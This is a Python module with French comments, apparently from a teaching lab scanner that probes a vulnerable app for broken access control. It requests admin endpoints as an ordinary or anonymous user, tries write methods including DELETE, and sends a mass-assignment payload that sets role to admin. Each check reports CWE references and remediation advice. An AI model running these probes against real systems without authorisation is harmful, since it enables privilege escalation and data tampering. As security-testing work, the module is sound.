# ============================================================
# BAC-Lab Engine — Module 2 : Privilege Escalation Prober
# Fichier: engine/modules/privesc_prober.py
#
# VULNÉRABILITÉ CIBLÉE : Broken Access Control — Élévation de Privilèges
# CWE     : CWE-285 (Improper Authorization) / CWE-862 (Missing Authorization)
# OWASP   : A01:2025 — Broken Access Control
#
# DESCRIPTION TECHNIQUE :
# L'élévation de privilèges (verticale) se produit quand un utilisateur
# standard peut accéder à des fonctions réservées aux administrateurs.
# Causes fréquentes :
#   - Contrôle d'accès implémenté uniquement côté frontend (JS)
#   - Vérification manquante sur certains endpoints (oubli)
#   - Rôle non vérifié sur les endpoints POST/PUT/DELETE
#   - JWT non vérifié pour le claim "role"
#
# EXEMPLE CONCRET SUR VULNBANK :
#   Alice (role=user) accède à GET /api/admin/users
#   → L'application retourne la liste de tous les utilisateurs.
#   → C'est un PrivEsc : Alice peut voir des données admin.
# ============================================================

from __future__ import annotations

from core.base_module import BaseModule
from core.http_client import HTTPClient
from core.result_models import ScanResult, Severity


class PrivEscProber(BaseModule):
    """
    Teste si un utilisateur standard peut accéder à des
    fonctionnalités réservées aux administrateurs.

    Stratégie de test :
    1. Identifier les endpoints admin dans la config
    2. Tenter d'y accéder avec un compte user normal
    3. Tenter d'y accéder sans authentification
    4. Tester toutes les méthodes HTTP (GET, POST, PUT, DELETE)
    5. Tenter de modifier son propre rôle via l'API
    """

    NAME         = "privesc_prober"
    DISPLAY_NAME = "Privilege Escalation Prober"
    DESCRIPTION  = (
        "Détecte les vulnérabilités d'élévation de privilèges en testant "
        "l'accès aux endpoints admin avec un compte utilisateur standard. "
        "CWE-285, CWE-862 | OWASP A01:2025"
    )

    def run(self) -> ScanResult:
        """Point d'entrée principal du module PrivEsc."""
        self._start()

        if not self._check_target_reachable():
            self.result.status = "failed"
            self.result.add_error("Cible inaccessible")
            return self._finish()

        try:
            # ÉTAPE 1 : S'authentifier comme user normal
            self.log.info("ÉTAPE 1 — Authentification comme utilisateur standard")
            user_token = self._authenticate_as("alice")

            # ÉTAPE 2 : Tester l'accès aux endpoints admin (authentifié user)
            self.log.info("ÉTAPE 2 — Test d'accès endpoints admin (compte user normal)")
            if user_token:
                self._test_admin_endpoints_as_user(user_token)

            # ÉTAPE 3 : Tester l'accès sans authentification
            self.log.info("ÉTAPE 3 — Test d'accès endpoints admin (non authentifié)")
            self._test_admin_endpoints_anonymous()

            # ÉTAPE 4 : Tester avec toutes les méthodes HTTP
            self.log.info("ÉTAPE 4 — Test de toutes les méthodes HTTP sur les endpoints admin")
            if user_token:
                self._test_http_methods(user_token)

            # ÉTAPE 5 : Tentative de self-promotion (changer son propre rôle)
            self.log.info("ÉTAPE 5 — Tentative de self-promotion de rôle")
            if user_token:
                self._test_role_self_promotion(user_token)

        except Exception as e:
            self.log.error(f"Erreur inattendue dans PrivEsc Prober: {e}", exc_info=True)
            self.result.add_error(str(e))

        return self._finish()

    # ─── ÉTAPE 2 : Accès admin avec compte user ───────────────

    def _test_admin_endpoints_as_user(self, user_token: str) -> None:
        """
        Teste chaque endpoint admin avec un compte utilisateur normal.
        Un accès réussi (200, 201) = élévation de privilèges confirmée.
        """
        privesc_cfg = self.config.privesc_config
        admin_endpoints = privesc_cfg.get("admin_endpoints", [])

        user_client = HTTPClient(self.config)
        user_client.set_token(user_token)

        self.log.info(f"  Test de {len(admin_endpoints)} endpoints admin...")

        for endpoint in admin_endpoints:
            try:
                response = user_client.get(endpoint)
                self._count_request()

                status = response.status_code

                # 200/201 = accès accordé → PrivEsc confirmé
                if status in (200, 201):
                    self.add_finding(
                        title=f"PrivEsc (vertical): accès admin non autorisé à {endpoint}",
                        severity=Severity.CRITICAL,
                        description=(
                            f"Un utilisateur avec le rôle 'user' peut accéder à l'endpoint "
                            f"admin '{endpoint}' qui devrait être réservé aux administrateurs. "
                            f"L'application ne vérifie pas le rôle de l'utilisateur avant "
                            f"d'autoriser l'accès."
                        ),
                        endpoint=f"{self.target_url}{endpoint}",
                        method="GET",
                        evidence=(
                            f"HTTP {status} avec token user — "
                            f"Réponse: {response.text[:400]}"
                        ),
                        remediation=(
                            "Implémenter un middleware de vérification de rôle sur tous "
                            "les endpoints /admin/*. Exemple Express.js :\n"
                            "  if (req.user.role !== 'admin') return res.status(403).json({error: 'Forbidden'})\n"
                            "Ne jamais gérer les autorisations uniquement côté frontend."
                        ),
                        cwe_id="CWE-285",
                        cvss_score=9.8,
                        request_sample=(
                            f"GET {endpoint} HTTP/1.1\n"
                            f"Authorization: Bearer <user_token>\n"
                            f"# Le token contient role=user mais l'accès est accordé"
                        ),
                        response_sample=response.text[:500],
                    )

                # 403 = protégé correctement (normal)
                elif status == 403:
                    self.log.info(f"  ✓ Protégé (403): {endpoint}")

                # 401 = non authentifié requis (normal)
                elif status == 401:
                    self.log.info(f"  ✓ Auth requise (401): {endpoint}")

                # 404 = n'existe pas (endpoint non implémenté)
                elif status == 404:
                    self.log.debug(f"  — Non trouvé (404): {endpoint}")

                # Autre code → intéressant à noter
                else:
                    self.log.debug(f"  ? Code inattendu ({status}): {endpoint}")
                    # 500 peut révéler l'existence de l'endpoint
                    if status == 500:
                        self.add_finding(
                            title=f"Erreur serveur sur endpoint admin: {endpoint}",
                            severity=Severity.MEDIUM,
                            description=(
                                f"L'endpoint {endpoint} retourne une erreur 500 quand "
                                f"accédé avec un compte user. Cela peut indiquer que "
                                f"l'endpoint existe mais n'est pas correctement sécurisé."
                            ),
                            endpoint=f"{self.target_url}{endpoint}",
                            method="GET",
                            evidence=f"HTTP 500 — {response.text[:200]}",
                            remediation="Vérifier les logs serveur et implémenter une gestion d'erreur appropriée.",
                            cwe_id="CWE-209",
                            cvss_score=3.1,
                        )

            except Exception as e:
                self.log.debug(f"Erreur sur {endpoint}: {e}")
                self.result.add_error(f"Erreur test {endpoint}: {e}")

        user_client.close()

    # ─── ÉTAPE 3 : Accès admin sans authentification ──────────

    def _test_admin_endpoints_anonymous(self) -> None:
        """
        Teste les endpoints admin sans aucun token.
        Accès anonyme à des endpoints admin = CRITICAL.
        """
        privesc_cfg = self.config.privesc_config
        admin_endpoints = privesc_cfg.get("admin_endpoints", [])

        anon_client = self.client.clone_unauthenticated()

        for endpoint in admin_endpoints:
            try:
                response = anon_client.get(endpoint, authenticated=False)
                self._count_request()

                if response.status_code in (200, 201):
                    self.add_finding(
                        title=f"Endpoint admin accessible anonymement: {endpoint}",
                        severity=Severity.CRITICAL,
                        description=(
                            f"L'endpoint admin '{endpoint}' est accessible SANS aucune "
                            f"authentification. N'importe qui sur Internet peut accéder "
                            f"aux fonctions d'administration sans se connecter."
                        ),
                        endpoint=f"{self.target_url}{endpoint}",
                        method="GET",
                        evidence=f"HTTP 200 sans aucun token — {response.text[:400]}",
                        remediation=(
                            "Implémenter un middleware d'authentification globale sur "
                            "toutes les routes /api/admin/*. Retourner 401 si aucun token."
                        ),
                        cwe_id="CWE-306",
                        cvss_score=9.8,
                    )

            except Exception as e:
                self.log.debug(f"Erreur accès anonyme {endpoint}: {e}")

        anon_client.close()

    # ─── ÉTAPE 4 : Test toutes méthodes HTTP ──────────────────

    def _test_http_methods(self, user_token: str) -> None:
        """
        Teste toutes les méthodes HTTP sur les endpoints admin.
        Un endpoint protégé en GET peut être vulnérable en POST/PUT/DELETE.
        """
        privesc_cfg = self.config.privesc_config
        admin_endpoints = privesc_cfg.get("admin_endpoints", [])[:3]  # Limiter
        methods = privesc_cfg.get("methods_to_test", ["GET", "POST", "PUT", "DELETE"])

        user_client = HTTPClient(self.config)
        user_client.set_token(user_token)

        for endpoint in admin_endpoints:
            for method in methods:
                if method == "GET":
                    continue  # Déjà testé ci-dessus

                try:
                    # Body minimal pour POST/PUT
                    body = {"test": "privesc_check"} if method in ("POST", "PUT") else None

                    if method == "POST":
                        response = user_client.post(endpoint, json=body)
                    elif method == "PUT":
                        response = user_client.put(endpoint, json=body)
                    elif method == "DELETE":
                        response = user_client.delete(endpoint)
                    else:
                        continue

                    self._count_request()

                    if response.status_code in (200, 201, 204):
                        self.add_finding(
                            title=f"PrivEsc: {method} {endpoint} accessible par un user",
                            severity=Severity.HIGH,
                            description=(
                                f"La méthode {method} sur l'endpoint admin '{endpoint}' "
                                f"est accessible par un utilisateur avec le rôle 'user'. "
                                f"Souvent, les développeurs protègent le GET mais oublient "
                                f"les méthodes d'écriture."
                            ),
                            endpoint=f"{self.target_url}{endpoint}",
                            method=method,
                            evidence=f"HTTP {response.status_code} — {response.text[:300]}",
                            remediation=(
                                "Vérifier le rôle de l'utilisateur pour TOUTES les méthodes HTTP, "
                                "pas seulement GET. Utiliser un middleware centralisé."
                            ),
                            cwe_id="CWE-862",
                            cvss_score=8.1,
                        )

                except Exception as e:
                    self.log.debug(f"Erreur {method} {endpoint}: {e}")

        user_client.close()

    # ─── ÉTAPE 5 : Self-promotion de rôle ────────────────────

    def _test_role_self_promotion(self, user_token: str) -> None:
        """
        Tente de modifier son propre rôle via l'API de profil.
        Exemple : PUT /api/user/profile {"role": "admin"}
        """
        profile_endpoints = [
            "/api/user/profile",
            "/api/user/update",
            "/api/account/settings",
        ]

        user_client = HTTPClient(self.config)
        user_client.set_token(user_token)

        for endpoint in profile_endpoints:
            try:
                # Tentative de mass assignment avec role=admin
                payload = {
                    "username": "alice",
                    "email": "alice@example.com",
                    "role": "admin",           # ← Tentative de self-promotion
                    "is_admin": True,          # ← Variante
                    "permissions": ["admin"],  # ← Autre variante
                }

                response = user_client.put(endpoint, json=payload)
                self._count_request()

                if response.status_code in (200, 201):
                    # Vérifier si la mise à jour a fonctionné
                    check_response = user_client.get(endpoint)
                    self._count_request()

                    try:
                        profile = check_response.json()
                        if profile.get("role") == "admin" or profile.get("is_admin"):
                            self.add_finding(
                                title="Mass Assignment: Auto-promotion au rôle admin",
                                severity=Severity.CRITICAL,
                                description=(
                                    f"L'endpoint '{endpoint}' permet à un utilisateur "
                                    f"standard de modifier son propre rôle en 'admin' "
                                    f"via une attaque de Mass Assignment. "
                                    f"Le serveur accepte des champs non autorisés dans la requête."
                                ),
                                endpoint=f"{self.target_url}{endpoint}",
                                method="PUT",
                                payload_used=str(payload),
                                evidence=f"Profil après update: {check_response.text[:400]}",
                                remediation=(
                                    "Utiliser une whitelist de champs modifiables. "
                                    "Ne jamais passer directement le body de la requête "
                                    "au modèle. Exemple: const allowed = ['username', 'email']; "
                                    "const update = _.pick(req.body, allowed);"
                                ),
                                cwe_id="CWE-915",
                                cvss_score=9.8,
                            )
                    except Exception:
                        pass  # Pas du JSON ou champ absent

            except Exception as e:
                self.log.debug(f"Erreur self-promotion sur {endpoint}: {e}")

        user_client.close()
